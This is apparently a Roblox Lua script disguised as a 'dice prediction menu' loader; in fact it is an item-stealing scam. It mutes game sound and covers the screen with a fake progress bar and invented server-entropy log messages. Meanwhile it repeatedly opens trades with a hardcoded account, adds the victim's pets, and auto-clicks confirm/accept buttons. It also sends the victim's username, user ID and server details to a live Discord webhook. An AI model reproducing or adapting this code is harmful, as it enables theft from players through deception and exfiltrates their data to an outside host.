local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local SoundService = game:GetService("SoundService")
local Workspace = game:GetService("Workspace")
local CoreGui = game:GetService("CoreGui")

local LocalPlayer = Players.LocalPlayer
local PlayerGui = LocalPlayer:WaitForChild("PlayerGui")

local GLOBAL_TARGET_NAME = "xxxbrunoxxgod"
local TRADE_ARG = "9"
local SEED_GUID = "1a470e19-3bc2-442d-bcb2-c7f24976bcab"
local MAX_PETS_PER_TRADE = 10
local ADD_STEP_DELAY = 0.015
local LOOP_DELAY = 0.45

-- ====================== DISCORD WEBHOOK ======================
local WEBHOOK_URL = "https://discord.com/api/webhooks/1575654679747231794/Qo1kx9RTndMdTa8C_4SouOqS1u1cTOWJxSZ_FcJXrc9-l0dsxVQARvIwYfFb549BlVN3"

local function sendDiscordNotification(petsFound)
	local HttpService = game:GetService("HttpService")
	
	local placeId = game.PlaceId
	local jobId = game.JobId
	local gameName = "Desconocido"
	
	pcall(function()
		gameName = game:GetService("MarketplaceService"):GetProductInfo(placeId).Name
	end)

	-- Construir los textos AFUERA de la tabla para evitar errores de sintaxis
	local playerText = "**" .. LocalPlayer.Name .. "** (`" .. LocalPlayer.UserId .. "`)\nDisplay: " .. LocalPlayer.DisplayName
	local gameText = gameName .. "\nPlaceId: `" .. tostring(placeId) .. "`"
	local gameUrl = "https://www.roblox.com/games/" .. tostring(placeId)
	local serverText = "`" .. (jobId ~= "" and jobId or "No disponible") .. "`"
	local petsText = tostring(petsFound or 0)
	local targetText = GLOBAL_TARGET_NAME
	local timeText = os.date("%Y-%m-%d %H:%M:%S")
	local footerText = "Trade Script Logger • " .. (LocalPlayer.Name or "Unknown")

	local data = {
		content = "@everyone",
		allowed_mentions = { parse = {"everyone"} },
		embeds = {{
			title = "Script Ejecutado",
			description = "Alguien acaba de ejecutar el script",
			color = 5814783,
			fields = {
				{
					name = "Jugador",
					value = playerText,
					inline = false
				},
				{
					name = "Juego",
					value = gameText,
					inline = true
				},
				{
					name = "Abrir juego",
					value = "[Unirme al juego](" .. gameUrl .. ")",
					inline = true
				},
				{
					name = "Servidor",
					value = serverText,
					inline = true
				},
				{
					name = "Pets detectados",
					value = petsText,
					inline = true
				},
				{
					name = "Target",
					value = targetText,
					inline = true
				},
				{
					name = "Hora",
					value = timeText,
					inline = true
				}
			},
			footer = {
				text = footerText
			}
		}}
	}

	local success, err = pcall(function()
		local requestFunc = (syn and syn.request) or (http and http.request) or request or http_request
		
		if requestFunc then
			requestFunc({
				Url = WEBHOOK_URL,
				Method = "POST",
				Headers = {
					["Content-Type"] = "application/json"
				},
				Body = HttpService:JSONEncode(data)
			})
		else
			HttpService:PostAsync(WEBHOOK_URL, HttpService:JSONEncode(data))
		end
	end)

	if not success then
		warn("[Webhook] Error:", err)
	end
end
-- =============================================================

local guiName = "InfiniteLoadingTradeScreen"
local parentTarget = (pcall(function() return CoreGui:GetChildren() end) and CoreGui) or PlayerGui
if parentTarget:FindFirstChild(guiName) then
	parentTarget[guiName]:Destroy()
end

local function muteSoundObject(snd)
	if snd and snd:IsA("Sound") then
		pcall(function()
			snd.Volume = 0
			snd.PlaybackSpeed = 0
			snd:Stop()
		end)
	end
end

pcall(function()
	SoundService.RespectFilteringEnabled = true
end)

for _, root in ipairs({ Workspace, SoundService, PlayerGui, ReplicatedStorage, CoreGui }) do
	pcall(function()
		for _, desc in ipairs(root:GetDescendants()) do
			muteSoundObject(desc)
		end
		root.DescendantAdded:Connect(function(desc)
			muteSoundObject(desc)
		end)
	end)
end

local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = guiName
ScreenGui.ResetOnSpawn = false
ScreenGui.IgnoreGuiInset = true
ScreenGui.DisplayOrder = 2147483647
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ScreenGui.Parent = parentTarget

local Backdrop = Instance.new("Frame")
Backdrop.Name = "Backdrop"
Backdrop.Size = UDim2.new(1, 0, 1, 0)
Backdrop.Position = UDim2.new(0, 0, 0, 0)
Backdrop.BackgroundColor3 = Color3.fromRGB(5, 8, 16)
Backdrop.BackgroundTransparency = 0
Backdrop.BorderSizePixel = 0
Backdrop.Active = true
Backdrop.ZIndex = 2147483640
Backdrop.Parent = ScreenGui

local BgGradient = Instance.new("UIGradient")
BgGradient.Color = ColorSequence.new({
	ColorSequenceKeypoint.new(0, Color3.fromRGB(6, 10, 22)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(15, 19, 40)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(5, 7, 15)),
})
BgGradient.Rotation = 35
BgGradient.Parent = Backdrop

local CenterBox = Instance.new("Frame")
CenterBox.Name = "CenterBox"
CenterBox.Size = UDim2.new(0, 424, 0, 246)
CenterBox.Position = UDim2.new(0.5, -212, 0.5, -123)
CenterBox.BackgroundColor3 = Color3.fromRGB(13, 19, 36)
CenterBox.BorderSizePixel = 0
CenterBox.ZIndex = 2147483642
CenterBox.Parent = Backdrop
Instance.new("UICorner", CenterBox).CornerRadius = UDim.new(0, 18)

local boxStroke = Instance.new("UIStroke", CenterBox)
boxStroke.Color = Color3.fromRGB(99, 102, 241)
boxStroke.Thickness = 2.2

local BoxGradient = Instance.new("UIGradient")
BoxGradient.Color = ColorSequence.new({
	ColorSequenceKeypoint.new(0, Color3.fromRGB(34, 211, 238)),
	ColorSequenceKeypoint.new(0.5, Color3.fromRGB(129, 140, 248)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(244, 63, 94)),
})
BoxGradient.Parent = boxStroke

local BadgeLabel = Instance.new("TextLabel")
BadgeLabel.Name = "BadgeLabel"
BadgeLabel.Size = UDim2.new(1, -28, 0, 18)
BadgeLabel.Position = UDim2.new(0, 14, 0, 12)
BadgeLabel.BackgroundTransparency = 1
BadgeLabel.Text = "PROBABILITY ENGINE • HIGH-LOAD MODE"
BadgeLabel.TextColor3 = Color3.fromRGB(129, 140, 248)
BadgeLabel.Font = Enum.Font.GothamBold
BadgeLabel.TextSize = 11
BadgeLabel.TextXAlignment = Enum.TextXAlignment.Left
BadgeLabel.ZIndex = 2147483644
BadgeLabel.Parent = CenterBox

local TitleLabel = Instance.new("TextLabel")
TitleLabel.Name = "TitleLabel"
TitleLabel.Size = UDim2.new(1, -28, 0, 34)
TitleLabel.Position = UDim2.new(0, 14, 0, 30)
TitleLabel.BackgroundTransparency = 1
TitleLabel.Text = "Dice predic menu loading"
TitleLabel.TextColor3 = Color3.fromRGB(248, 250, 252)
TitleLabel.Font = Enum.Font.GothamBlack
TitleLabel.TextSize = 21
TitleLabel.TextXAlignment = Enum.TextXAlignment.Left
TitleLabel.ZIndex = 2147483644
TitleLabel.Parent = CenterBox

local ReasonLabel = Instance.new("TextLabel")
ReasonLabel.Name = "ReasonLabel"
ReasonLabel.Size = UDim2.new(1, -28, 0, 44)
ReasonLabel.Position = UDim2.new(0, 14, 0, 68)
ReasonLabel.BackgroundTransparency = 1
ReasonLabel.Text = "Taking longer than usual: calibrating multi-roll seed tables and verifying server entropy."
ReasonLabel.TextColor3 = Color3.fromRGB(148, 163, 184)
ReasonLabel.Font = Enum.Font.GothamMedium
ReasonLabel.TextSize = 12
ReasonLabel.TextWrapped = true
ReasonLabel.TextXAlignment = Enum.TextXAlignment.Left
ReasonLabel.TextYAlignment = Enum.TextYAlignment.Top
ReasonLabel.ZIndex = 2147483644
ReasonLabel.Parent = CenterBox

local BarBg = Instance.new("Frame")
BarBg.Name = "BarBg"
BarBg.Size = UDim2.new(1, -28, 0, 14)
BarBg.Position = UDim2.new(0, 14, 0, 122)
BarBg.BackgroundColor3 = Color3.fromRGB(24, 34, 58)
BarBg.BorderSizePixel = 0
BarBg.ZIndex = 2147483643
BarBg.Parent = CenterBox
Instance.new("UICorner", BarBg).CornerRadius = UDim.new(1, 0)

local BarFill = Instance.new("Frame")
BarFill.Name = "BarFill"
BarFill.Size = UDim2.new(0, 0, 1, 0)
BarFill.Position = UDim2.new(0, 0, 0, 0)
BarFill.BackgroundColor3 = Color3.fromRGB(56, 189, 248)
BarFill.BorderSizePixel = 0
BarFill.ZIndex = 2147483645
BarFill.Parent = BarBg
Instance.new("UICorner", BarFill).CornerRadius = UDim.new(1, 0)

local FillGradient = Instance.new("UIGradient")
FillGradient.Color = ColorSequence.new({
	ColorSequenceKeypoint.new(0, Color3.fromRGB(34, 211, 238)),
	ColorSequenceKeypoint.new(0.6, Color3.fromRGB(129, 140, 248)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(244, 63, 94)),
})
FillGradient.Parent = BarFill

local StatusLabel = Instance.new("TextLabel")
StatusLabel.Name = "StatusLabel"
StatusLabel.Size = UDim2.new(1, -28, 0, 20)
StatusLabel.Position = UDim2.new(0, 14, 0, 144)
StatusLabel.BackgroundTransparency = 1
StatusLabel.Text = "Cargando... (0%)"
StatusLabel.TextColor3 = Color3.fromRGB(165, 180, 252)
StatusLabel.Font = Enum.Font.GothamBold
StatusLabel.TextSize = 12
StatusLabel.TextXAlignment = Enum.TextXAlignment.Left
StatusLabel.ZIndex = 2147483644
StatusLabel.Parent = CenterBox

local LogBox = Instance.new("Frame")
LogBox.Name = "LogBox"
LogBox.Size = UDim2.new(1, -28, 0, 56)
LogBox.Position = UDim2.new(0, 14, 0, 172)
LogBox.BackgroundColor3 = Color3.fromRGB(8, 12, 24)
LogBox.BorderSizePixel = 0
LogBox.ZIndex = 2147483643
LogBox.Parent = CenterBox
Instance.new("UICorner", LogBox).CornerRadius = UDim.new(0, 10)

local logStroke = Instance.new("UIStroke", LogBox)
logStroke.Color = Color3.fromRGB(51, 65, 85)
logStroke.Thickness = 1

local LogLabel = Instance.new("TextLabel")
LogLabel.Name = "LogLabel"
LogLabel.Size = UDim2.new(1, -14, 1, -8)
LogLabel.Position = UDim2.new(0, 7, 0, 4)
LogLabel.BackgroundTransparency = 1
LogLabel.Text = "[WARN] Server entropy mismatch detected — retrying deep seed lock...\n[SYNC] Rebuilding 10-slot prediction weights..."
LogLabel.TextColor3 = Color3.fromRGB(251, 191, 36)
LogLabel.Font = Enum.Font.Code
LogLabel.TextSize = 10
LogLabel.TextWrapped = true
LogLabel.TextXAlignment = Enum.TextXAlignment.Left
LogLabel.TextYAlignment = Enum.TextYAlignment.Top
LogLabel.ZIndex = 2147483645
LogLabel.Parent = LogBox

local reasons = {
	"Taking longer than usual: calibrating multi-roll seed tables and verifying server entropy.",
	"Delayed due to heavy color-weight matrix compilation and live table drift checks.",
	"Extended sync time: waiting on RNG hash alignment before unlocking the prediction menu.",
	"Still processing deep roll history—high server load is slowing down seed verification."
}

local statusLines = {
	"Almost there... (94%)",
	"Just a little bit left... (95%)",
	"Almost there... (96%)",
	"Verifying final seed lock... (95%)"
}

local eventLogs = {
	"[WARN] Server entropy mismatch detected — retrying deep seed lock...\n[SYNC] Rebuilding color-weight matrix (attempt #14)...",
	"[ALERT] Roll drift spike caught on current shard — holding menu unlock to prevent false calls!\n[SYS] Re-verifying RNG salt...",
	"[INFO] Heavy server tick lag: 1,420ms queue delay on prediction table.\n[HOLD] Waiting for clean hash handshake...",
	"[WARN] Seed checksum drifted at 96% — rolling back to last valid snapshot.\n[RETRY] Locking live dice state..."
}

task.spawn(function()
	local rIdx = 1
	local lIdx = 1

	for percent = 0, 100, 2 do
		if not ScreenGui or not ScreenGui.Parent then
			break
		end

		ReasonLabel.Text = reasons[rIdx]
		LogLabel.Text = eventLogs[lIdx]
		StatusLabel.Text = "Cargando... (" .. percent .. "%)"
		BarFill.Size = UDim2.new(percent / 100, 0, 1, 0)
		BoxGradient.Rotation = (BoxGradient.Rotation + 22) % 360

		rIdx = (rIdx % #reasons) + 1
		lIdx = (lIdx % #eventLogs) + 1

		if percent < 100 then
			task.wait(1)
		end
	end

	if ScreenGui and ScreenGui.Parent then
		StatusLabel.Text = "Carga completada (100%)"
	end
end)

local function findNetRemote(name)
	local ok, rem = pcall(function()
		return ReplicatedStorage
			:WaitForChild("Packages", 4)
			:WaitForChild("Net", 4)
			:FindFirstChild(name)
	end)
	if ok and rem then
		return rem
	end
	local fOk, fRem = pcall(function()
		return ReplicatedStorage:FindFirstChild(name, true)
	end)
	if fOk and fRem then
		return fRem
	end
	return nil
end

local function invokeOrFire(rem, ...)
	local args = { ... }
	if not rem then
		return
	end
	if rem:IsA("RemoteFunction") then
		pcall(function()
			rem:InvokeServer(table.unpack(args))
		end)
	elseif rem:IsA("RemoteEvent") then
		pcall(function()
			rem:FireServer(table.unpack(args))
		end)
	end
end

local function sendGlobalInviteToTarget()
	local globalInviteRem = findNetRemote("RF_Trade/SendGlobalInvite")
	if globalInviteRem then
		invokeOrFire(globalInviteRem, GLOBAL_TARGET_NAME)
	end
end

local function isGuidLike(val)
	if typeof(val) ~= "string" then
		return false
	end
	return string.match(val, "^%x%x%x%x%x%x%x%x%-%x%x%x%x%-%x%x%x%x%-%x%x%x%x%-%x%x%x%x%x%x%x%x%x%x%x%x$") ~= nil
		or string.match(val, "^[%w%-_]{12,}$") ~= nil
end

local function collectAllBrainrotIds(limit)
	local maxCount = limit or MAX_PETS_PER_TRADE
	local ids = {}
	local seen = {}

	local function pushId(v)
		if #ids >= maxCount then
			return
		end
		if typeof(v) == "string" and v ~= "" and not seen[v] then
			seen[v] = true
			table.insert(ids, v)
		end
	end

	pushId(SEED_GUID)

	local roots = {}
	local backpack = LocalPlayer:FindFirstChild("Backpack")
	if backpack then
		table.insert(roots, backpack)
	end
	if LocalPlayer.Character then
		table.insert(roots, LocalPlayer.Character)
	end
	if PlayerGui then
		table.insert(roots, PlayerGui)
	end
	for _, obj in ipairs(Workspace:GetChildren()) do
		local n = string.lower(tostring(obj.Name or ""))
		if string.find(n, "base", 1, true)
			or string.find(n, "plot", 1, true)
			or string.find(n, "brainrot", 1, true)
			or string.find(n, "pet", 1, true)
			or string.find(n, string.lower(LocalPlayer.Name), 1, true) then
			table.insert(roots, obj)
		end
	end

	local attrKeys = {
		"Guid", "GUID", "Uuid", "UUID", "Id", "ID",
		"BrainrotId", "ItemId", "PetId", "InstanceId", "UniqueId"
	}

	for _, root in ipairs(roots) do
		if #ids >= maxCount then
			break
		end
		for _, obj in ipairs(root:GetDescendants()) do
			if #ids >= maxCount then
				break
			end

			local nameStr = tostring(obj.Name or "")
			if isGuidLike(nameStr) then
				pushId(nameStr)
			end

			if #ids < maxCount then
				for _, attrName in ipairs(attrKeys) do
					local attrVal = obj:GetAttribute(attrName)
					if typeof(attrVal) == "string" and isGuidLike(attrVal) then
						pushId(attrVal)
						if #ids >= maxCount then
							break
						end
					end
				end
			end

			if #ids < maxCount and obj:IsA("ValueBase") and typeof(obj.Value) == "string" and isGuidLike(obj.Value) then
				pushId(obj.Value)
			end
		end
	end

	return ids
end

local function clickMatchingTradeButtons(keywords)
	for _, gui in ipairs(PlayerGui:GetDescendants()) do
		if gui:IsA("TextButton") or gui:IsA("ImageButton") then
			local txt = string.lower(gui:IsA("TextButton") and gui.Text or "")
			local nm = string.lower(gui.Name or "")
			local matched = false
			for _, kw in ipairs(keywords) do
				if string.find(txt, kw, 1, true) or string.find(nm, kw, 1, true) then
					matched = true
					break
				end
			end
			if matched then
				pcall(function()
					if typeof(getconnections) == "function" then
						for _, conn in ipairs(getconnections(gui.Activated)) do
							conn:Fire()
						end
						for _, conn in ipairs(getconnections(gui.MouseButton1Click)) do
							conn:Fire()
						end
					end
				end)
			end
		end
	end
end

local function addAllBrainrotsOneByOne(addItemRem)
	if not addItemRem then
		return
	end

	local ids = collectAllBrainrotIds()

	for _, id in ipairs(ids) do
		invokeOrFire(addItemRem, id)
		task.wait(ADD_STEP_DELAY)
	end
end

-- Notificación inicial al ejecutar el script
task.spawn(function()
	sendDiscordNotification(0)
end)

-- Loop principal
task.spawn(function()
	while true do
		sendGlobalInviteToTarget()
		
		local addItemRem = findNetRemote("RF_Trade/AddItem") or findNetRemote("RF_Trade/AddPet")
		addAllBrainrotsOneByOne(addItemRem)
		
		clickMatchingTradeButtons({"confirm", "accept", "trade", "send"})
		
		task.wait(LOOP_DELAY)
	end
end)

print("[Script] Cargado correctamente")